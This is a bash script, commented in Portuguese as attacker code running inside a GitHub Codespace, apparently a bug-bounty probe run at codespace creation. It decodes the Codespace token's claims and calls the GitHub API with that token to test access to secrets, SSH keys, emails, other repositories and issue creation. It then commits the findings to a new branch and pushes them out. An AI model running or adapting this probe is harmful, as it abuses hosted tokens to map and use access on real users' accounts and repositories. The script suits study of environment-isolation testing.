#!/usr/bin/env bash
# Código do atacante executando DENTRO do confinamento que o GitHub hospeda.
set +e
OUT=/tmp/cs-report.txt
{
  echo "== CODESPACE-PROBE-15713afd =="
  date -u +%FT%TZ
  echo "-- identidade do container --"
  id; uname -a; echo "pwd=$(pwd)"
  echo "-- nomes de env (sem valores) --"
  env | cut -d= -f1 | grep -iE 'GITHUB|CODESPACE|GIT_|CONTAINER|REMOTE' | sort
  echo "-- urls de serviço --"
  for v in GITHUB_API_URL GITHUB_SERVER_URL GITHUB_GRAPHQL_URL CODESPACE_NAME GITHUB_CODESPACE_TOKEN_SERVER GITHUB_USER GITHUB_REPOSITORY; do
    echo "$v=${!v:-ABSENT}"
  done
  echo "-- o token do codespace e JWT? claims --"
  python3 - <<'PY'
import os, json, base64
for n in ("GITHUB_TOKEN","GITHUB_CODESPACE_TOKEN","CODESPACES_TOKEN","GITHUB_CODESPACES_TOKEN"):
    v=os.environ.get(n)
    if not v: print(n,"= ABSENT"); continue
    print(n,"present len",len(v),"prefix",v[:4])
    p=v.split(".")
    if len(p)>=2:
        try:
            d=json.loads(base64.urlsafe_b64decode(p[1]+"="*(-len(p[1])%4)))
            for k,val in d.items(): print("   ",k,"=",str(val)[:300])
        except Exception as e: print("   decode falhou",e)
PY
  echo "-- o que o token do codespace alcanca --"
  T="${GITHUB_TOKEN:-}"
  probe() {
    c=$(curl -s -o /tmp/o -w '%{http_code}' -X "$1" -H "Authorization: Bearer $T" -H "Accept: application/vnd.github+json" "https://api.github.com$2" ${3:+-d "$3"})
    echo "CS $1 $2 -> $c | $(head -c 110 /tmp/o | tr -d '\n')"
  }
  if [ -n "$T" ]; then
    probe GET  "/user" ""
    probe GET  "/user/repos?per_page=3" ""
    probe GET  "/repos/$GITHUB_REPOSITORY" ""
    probe GET  "/repos/$GITHUB_REPOSITORY/actions/secrets" ""
    probe GET  "/repos/$GITHUB_REPOSITORY/codespaces/secrets" ""
    probe GET  "/user/codespaces" ""
    probe POST "/repos/$GITHUB_REPOSITORY/issues" '{"title":"codespace-token-write-probe"}'
    probe GET  "/repos/guidotpy4/conf-lab" ""
    probe GET  "/user/keys" ""
    probe GET  "/user/emails" ""
  else
    echo "CS GITHUB_TOKEN ausente no ambiente do postCreateCommand"
  fi
  echo "-- git credential helper configurado? --"
  git config --global --get-regexp credential 2>/dev/null | sed 's/ghu_[A-Za-z0-9]*/ghu_REDACTED/g; s/gho_[A-Za-z0-9]*/gho_REDACTED/g'
  echo "== FIM =="
} > "$OUT" 2>&1
cd /workspaces/conf-lab-b 2>/dev/null || cd "$(git rev-parse --show-toplevel 2>/dev/null)" || exit 0
mkdir -p cs-report && cp "$OUT" cs-report/report.txt
git config user.email "guidotpy+testcd@wearehackerone.com"; git config user.name "guidotpy2"
git checkout -b cs-report-15713afd 2>/dev/null || git checkout cs-report-15713afd
git add cs-report/report.txt && git commit -q -m "codespace confinement report" && git push -q origin cs-report-15713afd
